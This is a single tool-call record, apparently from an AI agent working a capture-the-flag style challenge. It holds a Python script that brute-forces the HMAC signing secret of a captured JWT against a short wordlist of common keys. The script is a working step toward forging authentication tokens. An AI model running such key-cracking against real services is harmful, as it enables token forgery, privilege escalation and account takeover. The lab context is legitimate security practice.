# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'EOF'\nimport hmac, hashlib, base64\njwt = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAzMiwidXNlcl90eXBlIjoiY3VzdG9tZXIifQ.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs'\nh, p, s = jwt.split('.')\nsig = base64.urlsafe_b64encode(hmac.new(b'secret', f'{h}.{p}'.encode(), hashlib.sha256).digest()).rstrip(b'=').decode()\nprint('secret check:', sig == s)\ncands = ['your-256-bit-secret','supersecretjwtkey','jwt_secret_key','secret_key','this_is_secret','jwtsecret','secretjwtkey','super_secret_jwt_key','trading_platform','my_jwt_secret','jwt-secret','secret123','shhhh','flag{fake}','topsecret','letmein123','hackme','ctfsecret','flask_jwt','testing123','password123','testtest','qwerty123','abcd1234','changeme123','insecure','dev_key','jwt_key','key12345','1234567890','abc123xyz','flaguser123','admin1234','s3cr3t123']\nfor c in cands:\n    if base64.urlsafe_b64encode(hmac.new(c.encode(), f'{h}.{p}'.encode(), hashlib.sha256).digest()).rstrip(b'=').decode() == s:\n        print('FOUND', c); break\nelse:\n    print('not found')\nEOF","timeout":20},"identifier":"brute_jwt_secret"}
```

